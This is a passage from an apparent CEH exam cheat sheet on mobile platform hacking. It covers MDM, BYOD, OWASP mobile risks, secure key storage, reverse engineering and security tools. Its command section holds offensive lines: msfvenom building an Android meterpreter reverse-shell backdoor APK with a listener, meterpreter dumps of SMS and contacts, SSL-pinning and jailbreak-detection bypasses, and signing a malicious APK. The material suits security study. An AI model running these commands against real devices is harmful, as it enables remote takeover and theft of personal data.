| **Scalefusion MDM** | https://scalefusion.com |
| **ManageEngine Mobile Device Manager Plus** | https://www.manageengine.com |
| **Microsoft Intune** | https://www.microsoft.com |
| **SOTI MobiControl** | https://soti.net |
| **AppTec360** | https://www.apptec360.com |
| **Jamf Pro** | https://www.jamf.com |

---

## 13. BRING YOUR OWN DEVICE (BYOD)

BYOD allows employees to bring personal devices to workplace and use them for accessing organization resources.

**BYOD Benefits:** Increased productivity, employee satisfaction, work flexibility, lower costs.

**BYOD Risks:** Sharing confidential data on unsecured networks, data leakage, improper device disposal, support for many devices, mixing personal/corporate data, lost/stolen devices, lack of awareness, bypassing network policy rules, infrastructure issues, disgruntled employees, jailbreaking/rooting, inadequate backup, outdated software, shadow IT.

**BYOD Policy Implementation Principles:**
1. Define your requirements (segment employees; PIA; technology portfolio)
2. Select devices and build technology portfolio (MDM, virtual desktops, on-device software)
3. Develop policies (information security, data protection, confidentiality, tracking/monitoring, termination, Wi-Fi assessment, acceptable behavior)
4. Security (asset/identity management, storage controls, network access, DLP, etc.)
5. Support (process and capabilities for support calls)

---

## 14. MOBILE SECURITY GUIDELINES AND TOOLS

### 14.1 OWASP Top 10 Mobile Risks and Solutions

| Risk | Solutions |
|------|-----------|
| **Improper Credential Usage** | Avoid hardcoded credentials; encrypt credentials during transmission; use secure revocable access tokens; strong user authentication; rotate API keys/tokens |
| **Inadequate Supply Chain Security** | Secure coding practices; code review; testing; secure app signing/distribution; trusted third-party libraries; security protocols for updates; monitor supply chain incidents |
| **Insecure Authentication/Authorization** | Avoid weak authentication design; reinforce server-side authentication; Face ID/Touch ID; validate roles/permissions; local integrity checks |
| **Insufficient Input/Output Validation** | Strict input/output validation; context-specific validation; data integrity checks; regular security assessments |
| **Insecure Communication** | Assume network layer susceptible to eavesdropping; SSL/TLS for transport; strong cipher suites; trusted CA certificates; certificate pinning; SSL chain verification; no sensitive data over SMS/MMS |
| **Inadequate Privacy Controls** | Minimize PII processing; protect access with authentication/authorization; static/dynamic security checking tools |
| **Insufficient Binary Protections** | Code obfuscation; anti-tampering; local security checks; backend enforcement; integrity checks on app startup |
| **Security Misconfiguration** | Secure default settings; no hardcoded default credentials; no overly permissive file permissions; request only necessary permissions; disallow cleartext traffic; disable debugging in production; disable backup mode on Android; limit exported components |
| **Insecure Data Storage** | Robust encryption; HTTPS/SSL/TLS; secure restricted-access storage; robust access controls; input validation; secure session management |
| **Insufficient Cryptography** | Strong encryption algorithms with sufficient key length; secure key management (key vaults, HSMs); no custom encryption; HTTPS; validate certificates; SHA-256/bcrypt; salting; PBKDF2/bcrypt/scrypt |

### 14.2 General Guidelines for Mobile Platform Security
- Do not load too many applications; avoid auto-upload of photos
- Perform security assessment of application architecture
- Maintain configuration control and management
- Install applications from trusted stores
- Securely wipe data when disposing of device
- Do not share GPS information unless necessary
- Never connect two separate networks simultaneously (Wi-Fi and Bluetooth)
- Disable wireless access (Wi-Fi, Bluetooth) if not in use
- Use strong passcode with maximum length; idle timeout; lockout/wipe after attempts
- Update OS and apps regularly
- Enable remote management (MDM in enterprise)
- Do not allow rooting/jailbreaking
- Use remote wipe services (Find My Device, Find My iPhone)
- Encrypt storage; encrypt device and backups
- Perform periodic backup and synchronization
- Filter email-forwarding barriers; commercial DLP filters
- Configure application certification rules (signed apps only; sandbox; auto-lock)
- Harden browser permission rules
- Design and implement mobile device policies
- Control devices and applications; prohibit USB keys
- Press power button to lock device when not in use
- Use cellular data instead of public Wi-Fi
- Deploy anti-malware applications
- Enforce multi-factor authentication
- Always log off from mobile applications after use
- Use secure network protocols (TLS); discourage public Wi-Fi without VPN

### 14.3 Mobile Device Security Guidelines for Administrator
- Publish enterprise policy for consumer-grade devices and BYOD
- Publish enterprise policy for cloud
- Enable anti-virus in data center
- Specify allowable/prohibited application and data access levels
- Specify session timeout through Access Gateway
- Determine allowed Access Gateway authentication methods (No auth, Domain only, SMS auth, RSA SecurID, Domain + RSA SecurID)
- Develop mobile device security policy
- Develop system threat models
- Enable security settings before issuing devices
- Regularly maintain mobile device security (OS/apps updates, clock sync, reconfigure access privileges)
- Monitor policy compliance
- Test solutions before production
- Use management console to restrict open public Wi-Fi
- Employ UEM solutions (EMM, MAM)
- Utilize MTD platforms (behavior analysis)
- Employ biometrics (fingerprint, voice, facial, iris)
- Utilize CASB
- Use effective endpoint security
- Implement application protection and DLP policies
- Securely erase data before decommissioning
- Establish standard configurations (disable unnecessary services)

### 14.4 SMS Phishing Countermeasures (Excluded per instructions — countermeasures)
### 14.5 OTP Hijacking Countermeasures (Excluded per instructions — countermeasures)

---

## 15. CRITICAL DATA STORAGE: KEYSTORE AND KEYCHAIN

### 15.1 Android KeyStore Recommendations
- Employ authentication mechanisms (patterns, PINs, passwords, fingerprints)
- Use hardware-backed Android KeyStore
- Use encryption methods for non-readable data storage
- Implement authorization techniques for key creation/import
- Store master key and other keys in different locations
- Derive keys using user passphrase
- Store encryption keys in private location
- Encrypt data in SharedPreferences
- Follow principle of least privilege
- Do not hardcode sensitive data (API keys, tokens, credentials)
- Obfuscate code and data
- Encrypt data transmitted over network using TLS
- Use proper permissions for content providers

### 15.2 iOS Keychain Recommendations
- Employ authentication (Touch ID, Face ID, passcodes, passwords)
- Use hardware-backed 256-bit AES encryption
- Use ACLs to specify keychain accessibility
- Store only small chunks of data directly in keychain
- Specify AccessControlFlags to authenticate keys
- Implement mechanism to erase keychain data after app uninstall
- Encrypt data shared between app and extensions
- Follow secure coding practices (prevent buffer overflows, SQL injection)
- Use IPC securely for data sharing
- Ensure cloud storage offers encryption and secure data handling

---

## 16. REVERSE ENGINEERING MOBILE APPLICATIONS

Reverse engineering analyzes and extracts source code of software/application; used to disassemble, analyze design flaws, discover vulnerabilities, create duplicate/clone apps.

**Used to:**
- Read and understand source code
- Detect underlying vulnerabilities
- Scan for sensitive information embedded in source code
- Conduct malware analysis
- Regenerate application with modifications
- Verify compliance with security standards/regulations (GDPR, HIPAA)
- Understand compatibility with different platforms/devices
- Debug and troubleshoot issues
- Verify patent/copyright infringement

**Why effective:**
- Vulnerability discovery (insecure data storage, improper authentication, unpatched flaws)
- Malware analysis (understanding malicious app behavior)
- Understanding communication protocols (backend server communication weaknesses)
- Black-box testing (neutralize root detection, encryption, SSL obstacles)
- Static analysis in black-box testing (discover hardcoded credentials)
- Resilience assessment (breach app security defenses)
- Compliance and auditing (verify security measures; third-party component analysis)

---

## 17. MOBILE SECURITY TOOLS

### 17.1 Source Code Analysis Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Syhunt Mobile** | https://www.syhunt.com | Analyzes source code; 350+ vulnerability checks in Java/Android; 240+ checks in Swift/Objective-C/C; OWASP Mobile Top 10 scanning |
| **Android lint** | https://www.android.com | Source code analysis |
| **Zimperium's z3A** | https://www.zimperium.com | Source code analysis |
| **Appium** | https://appium.io | Source code analysis |
| **Selendroid** | https://selendroid.io | Source code analysis |
| **Infer** | https://fbinfer.com | Source code analysis |

### 17.2 Reverse Engineering Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Apktool** | https://apktool.org | Reverse engineering Android apps; decodes resources; rebuilds APK/JAR; smali debugging |
| **Androguard** | https://github.com | Reverse engineering tool |
| **Frida** | https://www.frida.re | Reverse engineering tool |
| **JEB** | https://www.pnfsoftware.com | Reverse engineering tool |
| **APK Editor Studio** | https://github.com | Reverse engineering tool |
| **Bytecode Viewer** | https://github.com | Reverse engineering tool |

**Apktool Commands:**
```
apktool d [App_package].apk    # Decode resources and AndroidManifest.xml
apktool b [app_directory]      # Rebuild decoded resources to APK
```

### 17.3 App Repackaging Detectors

| Tool | Source |
|------|--------|
| **Appdome** | https://www.appdome.com |
| **freeRASP for Android/iOS** | https://github.com |
| **wultra** | https://www.wultra.com |
| **iXGuard** | https://www.guardsquare.com |
| **AndroCompare** | https://github.com |
| **FSquaDRA 2** | https://github.com |

### 17.4 Mobile Protection Tools

| Tool | Source |
|------|--------|
| **Avast Antivirus & Security** | https://play.google.com |
| **Comodo Mobile Security** | https://www.comodo.com |
| **AVG Mobile Security** | https://www.avg.com |
| **Norton Mobile Security for iOS** | https://us.norton.com |
| **Mobile Security & Antivirus** | https://play.google.com |
| **Bitdefender Mobile Security** | https://play.google.com |
| **ESET Mobile Security Antivirus** | https://play.google.com |
| **WISeID Personal Vault** | https://play.google.com |

### 17.5 Mobile Anti-Spyware Tools

| Tool | Source |
|------|--------|
| **TotalAV** | https://www.totalav.com |
| **Certo: Anti Spyware & Security** | https://play.google.com |
| **Anti Spy Detector – Spyware** | https://play.google.com |
| **iAmNotified - Anti Spy System** | https://iamnotified.com |
| **Anti Spy** | https://www.protectstar.com |
| **Secury - Anti Spy Security** | https://apps.apple.com |

### 17.6 Mobile Pen Testing Toolkits

| Tool | Source | Description |
|------|--------|-------------|
| **ImmuniWeb MobileSuite** | https://www.immuniweb.com | ML-powered mobile pen testing; static, dynamic, interactive testing using SCA; Threat-Aware Risk Scoring; CVE/CWE/CVSSv3 scores |
| **Codified Security** | https://codifiedsecurity.com | Mobile pen testing toolkit |
| **Astra Security** | https://www.getastra.com | Mobile pen testing toolkit |
| **Appknox** | https://www.appknox.com | Mobile pen testing toolkit |
| **Data Theorem's Mobile Secure** | https://www.datatheorem.com | Mobile pen testing toolkit |
| **MobSF** | https://mobsf.live | Mobile Security Framework; static/dynamic analysis of APK, XAPK, APPX, IPA |

**MobSF Steps:**
1. Open https://mobsf.live/ and upload suspicious APK via "Upload & Analyze"
2. View analysis results (hash sum, component types, numbers)
3. Click PDF Report or Print Report for complete APK analysis report

### 17.7 Online Android Analyzers

| Tool | Source |
|------|--------|
| **Sixo Online APK Analyzer** | https://sisik.eu |
| **ShenmeApp** | https://www.shenmeapp.com |
| **KOODOUS** | https://koodous.com |
| **Android Apk decompiler** | http://www.javadecompilers.com |
| **Hybrid Analysis** | https://www.hybrid-analysis.com |
| **DeGuard** | http://apk-deguard.com |

---

## 18. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### drozer (Android Attack Surface)
```
dz> run app.package.list
dz> run app.package.list -f [string_name]
dz> run app.package.info -a [package_name]
dz> run app.package.attacksurface [package_name]
dz> run app.activity.info -a [package_name]
dz> run app.activity.start --component [package_name] [activity_name]
```

### ADB (Android Debug Bridge)
```
adb tcpip 5555
adb connect [device_ip_address]
adb devices
adb shell
adb shell pm list packages
adb shell pm list packages -3 -f
adb logcat > logcat.log
lsof -p [pid]
netstat -p | grep [pid]
apktool d [App_package].apk
```

### Apktool
```
apktool d [application_name.apk]     # Decompile
apktool b [application_directory]    # Recompile
```

### Metasploit (Android)
```
msf > search type:exploit platform:android
msf > search type:payload platform:android
msfvenom -p android/meterpreter/reverse_tcp --platform android -a dalvik LHOST=[IP] -o Desktop/Backdoor.apk
msf > use exploit/multi/handler
msf > set PAYLOAD android/meterpreter/reverse_tcp
msf > set LHOST [IP]
msf > set LPORT [Port]
msf > exploit
meterpreter > sysinfo
meterpreter > ipconfig / pwd / ps / dump_sms / dump_calllog / dump_contacts / webcam_list
```

### Frida
```
frida-ps -Uai                                              # List iOS/Android apps
frida -U -l [Hooking_file.js] -f [package_name]            # Hook Android app
```

### objection (iOS)
```
objection --gadget [AppName] explore
ios hooking watch class [Class_Name]
ios hooking watch method "-[Class_Name Method_Name]"
ios hooking set return_value "-[Class_Name iFunction_Name:]" true/false
ios sslpinning disable
ios jailbreak disable
```

### iOS Device Analysis
```
ssh root@[device_ip_address]                               # iOS shell (password: alpine)
ssh -p 2222 root@localhost                                 # iOS shell over USB
rvictl -s [UDID]                                           # iOS network interface for Wireshark
lsof -i                                                    # Open connections
lsof -i -a -p [pid]                                        # Open connections for process
r2 frida://usb//iGoat-Swift                                # r2frida session
```

### APK Signing
```
keytool -genkey -v -keystore ~/.android/debug.keystore -alias signkey -keyalg RSA -keysize 2048 -validity 20000
apksigner sign --ks ~/.android/debug.keystore --ks-key-alias signkey [malicious file].apk
```

---

## 19. COMPLETE MOBILE HACKING METHODOLOGY SUMMARY

| Phase | Technique | Tools | Key Steps/Commands |
|-------|-----------|-------|-------------------|
| **Reconnaissance** | OWASP Mobile Top 10, attack vector identification | OWASP, drozer | `dz> run app.package.attacksurface [pkg]` |
| **Android Rooting** | Firmware vulnerability exploitation, su binary | KingoRoot, One Click Root, Magisk, KingRoot, iRoot | `chmod +x /system/xbin/su` |
| **FRP Bypass** | Google Lock removal | 4ukey, Octoplus FRP | Click "Remove Google Lock (FRP)" |
| **Attack Surface ID** | Package info, exported components | drozer | `dz> run app.package.attacksurface [pkg]` |
| **Network Hacking** | MAC spoofing, rogue hotspot, port scan, MITM, DoS | zANTI, Kali NetHunter, LOIC | LOIC: UDP/HTTP/TCP flood |
| **ADB Exploitation** | ADB wireless (port 5555), PhoneSploit Pro | ADB, PhoneSploit Pro | Screen capture, dump info, install apps |
| **MITD Attack** | External storage tampering | Malicious app | Inject code into app update on external storage |
| **Spearphone** | Accelerometer-based loudspeaker recording | Malicious app | No special permissions needed |
| **Metasploit Android** | Payload creation, handler, meterpreter | msfvenom, Metasploit | `msfvenom -p android/meterpreter/reverse_tcp` |
| **Android Analysis** | Shell access, app enumeration, disassembly, logs | ADB, Frida, apktool | `adb shell`, `apktool d`, `frida-ps -Uai` |
| **SSL Pinning Bypass** | Reverse engineering, hooking | Apktool, Frida | `apktool d`, `frida -U -l hook.js -f pkg` |
| **Tap 'n Ghost** | NFC-based TAP, Ghost Touch | NFC tag emulator | Trigger URL via NFC |
| **iOS Jailbreaking** | Userland/iBoot/Bootrom exploits | checkra1n, palera1n, Redensa, Hexxa Plus | Extract repos via Hexxa Plus |
| **iOS Hacking** | Spyzie, Trustjacking, SeaShell | Spyzie, SeaShell, TrollStore | `ipa patch`, `listener on`, `devices -i` |
| **iOS Manipulation** | Cycript, method swizzling, Keychain Dumper | Cycript, Keychain Dumper | Method swizzling at runtime |
| **iOS Analysis** | objection, shell access, app listing, network sniffing | objection, Frida, Wireshark | `ios sslpinning disable`, `frida-ps -Uai` |
| **Reverse Engineering** | APK decompilation, source code analysis | Apktool, Androguard, MobSF, Syhunt | `apktool d`, MobSF upload & analyze |
| **MDM/BYOD** | Device management, policy enforcement | Scalefusion, Intune, Jamf Pro | Remote lock/wipe, policy enforcement |

---

*End of Cheat Sheet — CEH Module 17: Hacking Mobile Platforms*
